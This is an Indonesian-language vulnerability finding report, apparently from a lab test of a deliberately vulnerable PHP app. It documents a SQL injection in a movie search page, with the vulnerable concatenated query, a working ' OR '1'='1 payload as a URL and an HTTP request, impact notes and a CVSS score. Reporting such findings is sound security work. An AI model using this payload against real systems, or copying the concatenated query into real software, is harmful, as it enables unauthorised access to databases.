# 01 — SQL Injection (GET/Search)

## Informasi Temuan
- **File:** `sqli_1.php:143`
- **Kategori OWASP:** A03:2021 — Injection
- **CWE:** CWE-89 (SQL Injection)
- **Security Level:** Low (0)

## Deskripsi
Aplikasi tidak menggunakan prepared statement pada query pencarian film. Input dari parameter `title` langsung digabungkan ke query SQL melalui string concatenation:

```php
// sqli_1.php line 143 (VULNERABLE)
$sql = "SELECT * FROM movies WHERE title LIKE '%" . sqli($title) . "%'";
```

Pada security level `low`, fungsi `sqli()` memanggil `no_check()` yang mengembalikan input tanpa modifikasi.

## Proof of Concept

### Payload
```
http://localhost/sqli_1.php?title=%27%20OR%20%271%27=%271&action=search
```

### Decoded Payload
```sql
' OR '1'='1
```

### Request (Burp/curl)
```
GET /sqli_1.php?title=%27%20OR%20%271%27=%271&action=search HTTP/1.1
Host: localhost
Cookie: PHPSESSID=<session>; security_level=0
```

### Hasil
- **Normal query (`iron`):** 5 data cells (header) + 5 data rows = ~10 cells
- **SQLi payload:** 40 data cells — **seluruh isi tabel movies terbongkar**
- Query yang dieksekusi: `SELECT * FROM movies WHERE title LIKE '%' OR '1'='1%'`

### Dampak
- Seluruh data tabel `movies` terekspos
- Attacker dapat melanjutkan ke UNION-based injection untuk membaca tabel lain (users, blog, dll.)
- Potensi modifikasi data via stacked queries

## CVSS v3.1 (Sementara)
| Metrik | Nilai |
|---|---|
| AV | Network (N) |
| AC | Low (L) |
| PR | None (N) |
| UI | None (N) |
| S | Unchanged (U) |
| C | High (H) |
| I | High (H) |
| A | None (N) |
| **Vector** | CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N |
| **Skor** | **8.1 (High)** |
